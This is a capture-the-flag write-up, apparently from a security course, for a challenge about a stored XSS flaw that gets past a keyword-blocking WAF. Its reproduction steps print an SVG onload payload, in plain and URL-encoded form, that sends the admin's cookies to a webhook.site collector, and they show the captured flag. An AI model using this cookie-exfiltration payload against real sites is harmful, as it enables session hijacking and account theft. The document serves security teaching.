# Challenge `Give me more than a simple WAF` writeup

## Vulnerability
- The website is vulnerable to **Stored Cross-Site Scripting** (Stored XSS), beacuse the malicious payload is stored in the database through the feedback form and is later executed when the `admin` opens the submitted feature request.
- Despite the Web Application Firewall (WAF) was introduced to mitigate this issue, blocking specific keywords such as `script` and `img`, including case‑insensitive variations (`sCript`, `sCript`, etc.), this filtering approach is purely`ad‑hoc`, as it only checks for certain substrings rather than properly sanitizing or encoding user input. As a result, it fails to prevent execution of JavaScript through alternative HTML elements or attributes.

## Where
- The vulnerability resides in the feedback form, more concretely in the `Link of the bug/feature request you want to report on` field, which is rendered unsanitized in the admin panel.

## Impact
- This vulnerability allows an attacker to execute arbitrary JavaScript code in the admin's browser whenever the admin views the feedback entry. 
- By injecting a crafted payload into the feedback form, the attacker can execute malicious scripts in the victim's browser, extract sensitive cookies belonging to the `admin`, as well as exfiltrate these cookies to a controlled server by the attacker for later retrieval and exploitation.

## NOTE
- The flag obtained during exploitation was:
```
SSof{A_good_WAF_was_all_I_needed...}
```

## Steps to reproduce
1. Open a browser in private/incognito mode to ensure a clean session.

2. Navigate to the URL: `http://ssof2526.challenges.cwte.me:25252`

3. Create a temporary endpoint to collect incoming requests using `Webhook` site (`https://webhook.site`) and get the unique URL to a bin (`https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4`) where the content of the requests performed can be observed.

4. Craft the malicious payload of the `GET` request. As the WAF is blocking  `script`, `img`, and similar strings, but we can still use `<svg>` tag with an `onload` event, which does not contain any of the blocked substrings, to execute JavaScript:
```html
<svg onload="location='https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/'+document.cookie"/>
```

5. Encode the payload with `URL encoding` in order to avoid additional filtering:
```
%3Csvg%20onload%3D%22location%3D'https%3A%2F%2Fwebhook.site%2Fdfd68f8c-8f78-4bea-a4f8-26158c074ef4%2F'%2Bdocument.cookie%22%2F%3E
```

6. Craft the final link that will be sent:
```
http://ssof2526.challenges.cwte.me:25252/?search=%3Csvg%20onload%3D%22location%3D'https%3A%2F%2Fwebhook.site%2Fdfd68f8c-8f78-4bea-a4f8-26158c074ef4%2F'%2Bdocument.cookie%22%2F%3E
```

4. Insert that payload into the `link` field, and click on the `Submit` button in the feedback form.

5. The website will answer with:
```
Thanks, we will now access http://ssof2526.challenges.cwte.me:25252/?search=%3Csvg%20onload%3D%22location%3D'https%3A%2F%2Fwebhook.site%2Fdfd68f8c-8f78-4bea-a4f8-26158c074ef4%2F'%2Bdocument.cookie%22%2F%3E and take your feedback into consideration.
```

6. Wait until the `admin` opens the feedback entry. Then, the stored XSS executes in its browser, sending their cookies to the controlled `Webhook` endpoint.

7. Now we can inspect the captured request accessing the server's dashboard:
```
https://webhook.site/#!/view/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/
```
 
8. By inspecting the corresponding `GET` request received on the `Webhook` endpoint, we can extract the admin’s `SECRET` cookie, which contains the flag as the value.
The contents are visible directly in the `GET`'s URL:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof%7BA_good_WAF_was_all_I_needed...%7D
```

9. After decode the `URL encoding` of the `GET`, we can see in plain the cookie `SECRET` and its value:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof{A_good_WAF_was_all_I_needed...}
```

 